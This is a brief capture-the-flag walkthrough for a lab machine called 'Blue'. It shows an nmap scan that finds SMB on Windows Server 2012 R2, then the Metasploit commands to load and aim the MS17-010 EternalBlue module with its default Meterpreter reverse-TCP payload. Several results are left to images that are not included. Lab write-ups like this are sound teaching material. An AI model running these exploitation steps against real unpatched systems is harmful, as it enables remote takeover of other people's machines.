# BLUE
Machine name: Blue | level: Easy | Type: CTF
## INTRODUCTION 
This Machine contains vulnerability the MS17-010 security patch missing. Challenge is to find the users flags in the machine.
## Step 1 : INFORMATION GATHERING
### nmap
nmap -sV -sC -p- 10.48.181.86 --open 
```
Starting Nmap 7.95 ( https://nmap.org ) at 2026-08-10 04:10 EDT
Nmap scan report for 10.48.181.86
Host is up (0.41s latency).
Not shown: 65250 closed tcp ports (reset), 272 filtered tcp ports (no-response)
Some closed ports may be reported as filtered due to --defeat-rst-ratelimit
PORT      STATE SERVICE       VERSION
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp   open  microsoft-ds  Windows Server 2012 R2 Datacenter 9600 microsoft-ds
```
see the full result in image : 
## Step 2 : ENUMERATION
### Searching on Web about the services
see the imaage : 

## Step3 : EXPLOITATION 
### Metasploit
msfconsole
```
[*] Starting persistent handler(s)...
msf >
```
search eternal blue
```
msf > search eternal blue

Matching Modules
================

   #   Name                                           Disclosure Date  Rank     Check  Description
   -   ----                                           ---------------  ----     -----  -----------
   0   exploit/windows/smb/ms17_010_eternalblue       2017-03-14       average  Yes    MS17-010 EternalBlue SMB Remote Windows Kernel Pool Corruption
```

use exploit/windows/smb/ms17_010_eternalblue
options
```
[*] No payload configured, defaulting to windows/x64/meterpreter/reverse_tcp
msf exploit(windows/smb/ms17_010_eternalblue) > options

Module options (exploit/windows/smb/ms17_010_eternalblue):

   Name           Current Setting  Required  Description
   ----           ---------------  --------  -----------
   RHOSTS                          yes       The target host(s), see https://docs.metasploit.com/docs/using-metasploit/basi
                                             cs/using-metasploit.html
```
see image :
set rhost 10.48.181.86
```
msf exploit(windows/smb/ms17_010_eternalblue) > set rhost 10.48.181.86
rhost => 10.48.181.86
```
image : 
run the command "exploit" or "run"
see the result in: 

